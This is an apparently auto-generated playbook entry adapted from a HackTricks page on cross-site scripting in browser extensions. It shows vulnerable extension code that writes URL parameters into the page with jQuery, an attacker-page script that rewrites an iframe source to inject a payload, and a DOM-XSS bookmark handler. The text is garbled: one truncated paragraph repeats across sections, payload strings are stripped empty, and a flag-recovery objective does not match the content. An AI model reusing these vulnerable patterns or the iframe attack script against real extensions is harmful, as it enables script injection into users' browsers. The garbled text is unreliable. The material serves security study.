# BrowExt - XSS Example

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2139054BE7346E7D`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful script: An overly permissive Content Security Policy such as: allows the execution of JavaScript, making the system vulnerable to XSS attacks. An alternative approach to provoke the XSS involves creating a

## Concept

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful script: An overly permissive Content Security Policy such as: allows the execution of JavaScript, making the system vulnerable to XSS attacks. An alternative approach to provoke the XSS involves creating a

## Objective

Reproduce the documented solution for BrowExt - XSS Example and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Cross-Site Scripting (XSS) through Iframe
- Cross-Site Scripting (XSS) through Iframe (command 2)
- Cross-Site Scripting (XSS) through Iframe (command 3)
- DOM-based XSS + ClickJacking

## Phases

### analysis: Cross-Site Scripting (XSS) through Iframe

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```javascript
chrome.storage.local.get("message", result => {
  let constructedURL = chrome.runtime.getURL("message.html") +
    "?content=" + encodeURIComponent(result.message) +
    "&redirect=https://example.net/details";
  frame.src = constructedURL;
});
```

### analysis: Cross-Site Scripting (XSS) through Iframe (command 2)

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```javascript
$(document).ready(() => {
  let urlParams = new URLSearchParams(window.location.search);
  let userContent = urlParams.get("content");
  $(document.body).html(`${userContent} Details`);
  $('#detailBtn').on('click', () => {
    let destinationURL = urlParams.get("redirect");
    chrome.tabs.create({ url: destinationURL });
  });
});
```

### analysis: Cross-Site Scripting (XSS) through Iframe (command 3)

In this setup, a content script is implemented to instantiate an Iframe, incorporating a URL with query parameters as the source of the Iframe: A publicly accessible HTML page, message.html, is designed to dynamically add content to the document body based on the parameters in the URL: A malicious script is executed on an adversary's page, modifying the content parameter of the Iframe's source to introduce a XSS payload. This is achieved by updating the Iframe's source to include a harmful scrip

```javascript
setTimeout(() => {
  let targetFrame = document.querySelector("iframe").src;
  let baseURL = targetFrame.split('?')[0];
  let xssPayload = "";
  let maliciousURL = `${baseURL}?content=${encodeURIComponent(xssPayload)}`;

  document.querySelector("iframe").src = maliciousURL;
}, 1000);
```

### analysis: DOM-based XSS + ClickJacking

This example was taken from the original post writeup. The core issue arises from a DOM-based Cross-site Scripting (XSS) vulnerability located in /html/bookmarks.html. The problematic JavaScript, part of bookmarks.js, is detailed below: This snippet fetches the value from the txtName input field and uses string concatenation to generate HTML, which is then appended to the DOM using jQuery’s .append() function. Typically, the Chrome extension's Content Security Policy (CSP) would prevent such vul

```javascript
$('#btAdd').on('click', function() {
    var bookmarkName = $('#txtName').val();
    if ($('.custom-button .label').filter(function() {
        return $(this).text() === bookmarkName;
    }).length) return false;

    var bookmarkItem = $('');
    bookmarkItem.html('' + bookmarkName + '');
    bookmarkItem.append('x');
    bookmarkItem.attr('data-title', bookmarkName);
    bookmarkItem.data('timestamp', (new Date().getTime()));
    $('section.bookmark-container .existing-items').append(bookmarkItem);
    persistData();
});
```

**Expected:** "web_accessible_resources": [
    "html/bookmarks.html",
    "dist/*",
    "assets/*",
    "font/*",
    [...]
],

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
